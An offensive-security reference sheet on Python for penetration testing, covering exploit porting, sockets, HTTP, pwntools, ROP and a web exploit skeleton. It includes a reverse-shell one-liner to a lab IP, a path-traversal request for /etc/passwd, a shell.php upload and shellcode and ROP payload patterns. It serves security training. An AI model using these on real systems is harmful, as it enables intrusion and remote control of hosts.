# Python

**Tags:** `#python` `#scripting` `#exploit` `#networking` `#postexploit` `#tooldev`

The most versatile scripting language in offensive security. Used for exploit modification, custom tooling, network programming, data parsing, web interaction, and binary exploitation. Python 3 is standard — some legacy exploits are Python 2 only.

**Version check:** `python3 --version` / `python --version`

> [!note]
> Newer public exploits are Python 3, but many older ones on ExploitDB are Python 2. See [[#Running and Porting Old Exploits]].

---

## Running and Porting Old Exploits

Fastest first:

```bash
# 1. Run it as it is, if it only needs the standard library
python2 exploit.py

# 2. Convert the syntax. Python 3.13 removed 2to3, so borrow 3.12 through uv (-w edits the file: keep a copy)
cp exploit.py exploit.py2.bak
uv run --no-project --python 3.12 python -m lib2to3 -w -n exploit.py

# 3. Give one script its own libraries without touching the system Python
uv run --no-project --with requests --with pwntools python exploit.py
```

The converter fixes `print`, `raw_input` and `urllib2`. It can't fix text versus bytes, so do that by hand:

| Error | Fix |
|---|---|
| `a bytes-like object is required, not 'str'` | Send bytes: `s.send(b"USER x")` or `.encode("latin-1")` |
| `can only concatenate str (not "bytes") to str` | Make every part of the payload bytes: `b"A" * 100 + struct.pack(...)` |
| Payload bytes above `\x7f` arrive changed | `.encode()` uses UTF-8. Use `b"..."` or `.encode("latin-1")` |
| `No module named 'telnetlib'` (or `crypt`, `cgi`, `imp`) | Removed in 3.12/3.13. Kali packages stand-ins for some; otherwise run with `--python 3.11` |
| `string.letters`, `dict.has_key` | `string.ascii_letters`, `key in dict` |

Read an exploit before running it, especially any encoded blob.

---

## Quick HTTP Server

```bash
# Serve current directory
python3 -m http.server 8001

# Bind to specific interface
python3 -m http.server 8001 --bind 10.10.14.5

# Python 2
python -m SimpleHTTPServer 8001
```

---

## Networking

```python
# TCP client. One recv() returns only what has arrived so far, so loop until the server closes
import socket

def recv_all(s):
    out = b""
    while chunk := s.recv(4096):
        out += chunk
    return out

with socket.create_connection(("10.10.10.10", 80), timeout=5) as s:
    s.sendall(b"GET / HTTP/1.0\r\n\r\n")
    print(recv_all(s))

# TLS version (no certificate check)
import ssl
ctx = ssl._create_unverified_context()
with socket.create_connection(("10.10.10.10", 443), timeout=5) as raw:
    with ctx.wrap_socket(raw, server_hostname="target.com") as s:
        s.sendall(b"GET / HTTP/1.0\r\nHost: target.com\r\n\r\n")
        print(recv_all(s))

# TCP server (listener)
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 9001))
s.listen(1)
conn, addr = s.accept()
print(f"[+] Connection from {addr}")
while True:
    data = conn.recv(1024)
    if not data: break
    conn.sendall(data)

# UDP
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.settimeout(5)      # without this, recvfrom waits forever when nothing answers
s.sendto(b"data", ("10.10.10.10", 161))
data, addr = s.recvfrom(4096)
```

---

## HTTP Requests

```python
import requests

# GET
r = requests.get("http://10.10.10.10/page", timeout=10)
print(r.status_code, r.text)

# POST (form)
r = requests.post("http://10.10.10.10/login", data={"user": "admin", "pass": "password"})

# POST (JSON)
r = requests.post("http://10.10.10.10/api", json={"key": "value"})

# Custom headers
headers = {"X-Forwarded-For": "127.0.0.1", "Authorization": "Bearer token"}
r = requests.get("http://10.10.10.10/admin", headers=headers)

# Session (persist cookies)
s = requests.Session()
s.post("http://10.10.10.10/login", data={"user": "admin", "pass": "password"})
r = s.get("http://10.10.10.10/dashboard")

# Proxy through Burp
proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}
r = requests.get("http://10.10.10.10/", proxies=proxies, verify=False)

# Ignore SSL warnings
import urllib3
urllib3.disable_warnings()
r = requests.get("https://10.10.10.10/", verify=False)

# File upload
files = {"file": ("shell.php", open("shell.php", "rb"), "application/octet-stream")}
r = requests.post("http://10.10.10.10/upload", files=files)

# Don't follow the redirect (many logins show success only in the 302)
r = requests.post("http://10.10.10.10/login", data={"user": "a", "pass": "b"}, allow_redirects=False)
print(r.status_code, r.headers.get("Location"))

# Send a path exactly as written
s = requests.Session()
req = s.prepare_request(requests.Request("GET", "http://10.10.10.10/"))
req.url = "http://10.10.10.10/static/../../etc/passwd"
print(s.send(req, timeout=10).text)
```

> [!warning] **`requests` cleans up `../` before sending**
> `requests.get("http://host/a/../../etc/passwd")` really asks for `/etc/passwd`, so a path traversal test fails without telling you. Use the prepared request above, or `curl --path-as-is`.

> [!tip] Always pass `timeout=`. Without it, `requests` can wait forever on a silent host.

---

## Subprocess / OS Interaction

```python
import subprocess, os

# Run command, capture output
result = subprocess.run(["nmap", "-sV", "10.10.10.10"], capture_output=True, text=True)
print(result.stdout)

# Stop it if it hangs (raises subprocess.TimeoutExpired)
subprocess.run(["nmap", "-sV", "10.10.10.10"], timeout=300)

# Shell command (never build this string from target data: use the list form above)
result = subprocess.run("cat /etc/passwd | grep root", shell=True, capture_output=True, text=True)

# Interactive (inherit terminal)
subprocess.run(["bash"])

# os.system (simple, no output capture)
os.system("id")

# Environment
os.environ["PATH"]
os.getenv("HOME", "/tmp")

# File ops
os.path.exists("/etc/shadow")
os.listdir("/tmp")
os.getcwd()
os.chdir("/tmp")
```

---

## File I/O

```python
# Read
with open("file.txt", "r") as f:
    content = f.read()          # entire file
    lines = content.splitlines()   # a second f.read() or f.readlines() would return nothing

# Write
with open("output.txt", "w") as f:
    f.write("data\n")

# Append
with open("log.txt", "a") as f:
    f.write("entry\n")

# Binary
with open("file.exe", "rb") as f:
    data = f.read()

with open("out.exe", "wb") as f:
    f.write(data)

# Wordlist, one line at a time. rockyou.txt isn't valid UTF-8, so latin-1 avoids UnicodeDecodeError
with open("rockyou.txt", encoding="latin-1") as f:
    for line in f:
        word = line.rstrip("\r\n")     # strip() would also remove real leading/trailing spaces
```

---

## Encoding / Crypto

```python
import base64, hashlib, binascii

# Base64
encoded = base64.b64encode(b"data").decode()
decoded = base64.b64decode("ZGF0YQ==")

# URL-safe base64
base64.urlsafe_b64encode(b"data")

# Hex
binascii.hexlify(b"\x41\x42").decode()     # "4142"
binascii.unhexlify("4142")                  # b"AB"
bytes.fromhex("4142")                       # b"AB"

# Hashing
hashlib.md5(b"password").hexdigest()
hashlib.sha256(b"password").hexdigest()
hashlib.sha1(b"data").digest()              # raw bytes

# XOR
def xor(data, key):
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

# ROT13
import codecs
codecs.decode("uryyb", "rot_13")

# URL encode
from urllib.parse import quote, unquote, urlencode
quote("payload <script>")
quote("/path/to/file", safe="")   # encode slashes too
unquote("%2Fetc%2Fpasswd")
urlencode({"user": "admin", "pass": "p@ss"})
```

---

## Struct / Binary Parsing

```python
import struct

# Pack integers to bytes
struct.pack("<I", 0xdeadbeef)     # little-endian 32-bit unsigned int
struct.pack(">H", 1337)           # big-endian 16-bit unsigned short
struct.pack("<QI", 0x41414141, 5) # 64-bit + 32-bit

# Unpack bytes to integers
val, = struct.unpack("<I", b"\xef\xbe\xad\xde")
a, b = struct.unpack("<HH", data[0:4])

# Format characters
# < = little-endian, > = big-endian
# B = uint8, H = uint16, I = uint32, Q = uint64
# b = int8,  h = int16,  i = int32,  q = int64
# s = char[], p = pascal string

# Build binary payload
payload = b"\x41" * 100
payload += struct.pack("<Q", 0xdeadbeefcafebabe)
payload += b"\x90" * 16   # NOP sled
payload += shellcode
```

---

## Exploit Development Patterns

```python
# Cyclic pattern without pwntools. Every 4-byte window is unique, so an offset has one answer
def cyclic(length, alphabet=b"abcdefghijklmnopqrstuvwxyz", n=4):
    k, a, out = len(alphabet), [0] * len(alphabet) * n, bytearray()
    def db(t, p):
        if len(out) >= length: return
        if t > n:
            if n % p == 0: out.extend(alphabet[i] for i in a[1:p + 1])
        else:
            a[t] = a[t - p]; db(t + 1, p)
            for j in range(a[t - p] + 1, k):
                a[t] = j; db(t + 1, t)
    db(1, 1)
    return bytes(out[:length])

# EIP was 0x6b616169 at the crash:
import struct
print(cyclic(5000).find(struct.pack("<I", 0x6b616169)))     # 1032

# pwntools: uv run --no-project --with pwntools python exploit.py
from pwn import *

context.binary = elf = ELF("./binary")    # sets arch, bits and endianness for you

p = process("./binary")           # local
p = remote("10.10.10.10", 9001)  # remote
p = gdb.debug("./binary")        # with gdb

p.send(payload)
p.sendline(payload)
p.recv(1024)
p.recvuntil(b"prompt: ")
p.interactive()

# Offset to the return address on amd64 (needs core dumps: ulimit -c unlimited)
p.sendlineafter(b"prompt: ", cyclic(400, n=8)); p.wait()
offset = cyclic_find(p.corefile.read(p.corefile.rsp, 8), n=8)

# ROP (system must be in the binary, or load libc as its own ELF)
rop = ROP(elf)
rop.raw(rop.find_gadget(["ret"]))         # 16-byte stack alignment; system() can crash without it
rop.call("system", [next(elf.search(b"/bin/sh"))])
print(rop.dump())
payload = flat({offset: rop.chain()})

# Shellcode
shellcode = asm(shellcraft.linux.sh())
```

---

## Argument Parsing

```python
import argparse

parser = argparse.ArgumentParser(description="Exploit for CVE-XXXX-XXXX")
parser.add_argument("host", help="Target IP")
parser.add_argument("port", type=int, help="Target port")
parser.add_argument("-u", "--user", default="admin", help="Username")
parser.add_argument("-p", "--password", required=True, help="Password")
parser.add_argument("-v", "--verbose", action="store_true")
args = parser.parse_args()

# Usage: python3 exploit.py 10.10.10.10 8080 -p password -v
print(f"[*] Targeting {args.host}:{args.port}")
```

### Web Exploit Skeleton

Checks first, runs one command, and can go through Burp:

```python
#!/usr/bin/env python3
import argparse, sys
import requests, urllib3
urllib3.disable_warnings()

def main():
    ap = argparse.ArgumentParser(description="CVE-XXXX-XXXX")
    ap.add_argument("url", help="http://target:8080")
    ap.add_argument("-c", "--cmd", default="id")
    ap.add_argument("--check", action="store_true", help="only test for the bug")
    ap.add_argument("--proxy", help="http://127.0.0.1:8080")
    args = ap.parse_args()

    base = args.url.rstrip("/")
    s = requests.Session()
    s.verify = False
    if args.proxy:
        s.proxies = {"http": args.proxy, "https": args.proxy}

    try:
        r = s.get(base + "/version", timeout=10)
        if "VulnApp 1.0" not in r.text:
            sys.exit("[-] Not vulnerable, or the version is hidden")
        print("[+] Looks vulnerable")
        if args.check:
            return
        r = s.post(base + "/exec", data={"cmd": args.cmd}, timeout=10)
        r.raise_for_status()
        print(r.text)
    except requests.RequestException as e:
        sys.exit(f"[-] Request failed: {e}")

if __name__ == "__main__":
    main()
```

---

## Threading / Concurrency

```python
import threading, queue

# Basic thread
def worker(target):
    # do work
    pass

threads = []
for ip in targets:
    t = threading.Thread(target=worker, args=(ip,))
    threads.append(t)
    t.start()
for t in threads:
    t.join()

# Thread pool (cleaner). result() re-raises errors; if you never call it, failures are silent
from concurrent.futures import ThreadPoolExecutor, as_completed
with ThreadPoolExecutor(max_workers=20) as executor:
    jobs = {executor.submit(worker, t): t for t in targets}
    for job in as_completed(jobs):
        try:
            print(jobs[job], job.result())
        except Exception as e:
            print(jobs[job], "failed:", e)

# Port scan
import socket
def check(port, host="10.10.10.10"):
    with socket.socket() as s:
        s.settimeout(1)
        return port if s.connect_ex((host, port)) == 0 else None
with ThreadPoolExecutor(100) as ex:
    print([p for p in ex.map(check, range(1, 1025)) if p])

# Thread-safe output
lock = threading.Lock()
def safe_print(msg):
    with lock:
        print(msg)
```

---

## Regular Expressions

```python
import re

# Find all matches
re.findall(r"\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}", text)  # IPs
re.findall(r"[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+", text)  # emails
re.findall(r"password[\"']?\s*[:=]\s*[\"']?([^\s\"']+)", text, re.I)

# Search (first match)
m = re.search(r"token=([a-f0-9]+)", response)
if m:
    token = m.group(1)

# Substitution
re.sub(r"<[^>]+>", "", html)     # strip HTML tags

# Flags
re.I     # case insensitive
re.M     # multiline
re.S     # dot matches newline
```

---

## One-Liners

```bash
# Run inline
python3 -c "import socket; print(socket.gethostbyname('target.com'))"

# Reverse shell
python3 -c "import socket,subprocess,os; s=socket.socket(); s.connect(('10.10.14.5',9001)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(['/bin/sh','-i'])"

# Base64 encode
python3 -c "import base64; print(base64.b64encode(open('file.bin','rb').read()).decode())"

# URL decode
python3 -c "from urllib.parse import unquote; print(unquote('%2Fetc%2Fpasswd'))"

# Hash
python3 -c "import hashlib; print(hashlib.md5(b'password').hexdigest())"

# Simple port scan (fine on a LAN; hangs for minutes per filtered port, so prefer the threaded version above)
python3 -c "import socket; [print(p) for p in range(1,1025) if not socket.socket().connect_ex(('10.10.10.10',p))]"
```

---

> [!note] **Lab-checked 2026-12-22** (Python 3.14 on Kali, local servers and a small test binary)
> - **Run:** sockets, `requests` examples, file handling, thread pool and port scan, the cyclic function, the converter, the exploit skeleton (mock app), and pwntools from offset to a working ROP call.
> - **Not run:** UDP, `gdb.debug`, the one-line reverse shell and running through Burp.
> - **macOS/Windows:** the scripts are portable, but `python2` isn't included, `pty` is Unix only, and Windows uses `py -3`. UNTESTED-WINDOWS, UNTESTED-MACOS.

> [!note] **See also** — [[Tools/Web/Playwright|Playwright]] — when `requests` isn't enough (JS-rendered pages, SPA API discovery, XSS execution checks, scripted logins via `storage_state`). [[pwntools]] for binary exploitation in depth, [[impacket]] for Windows protocols, [[Tools/Scripting/Bash|Bash]] and [[Tools/Scripting/Ruby|Ruby]] for the same jobs in other languages.

---

*Created: 2026-03-13*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
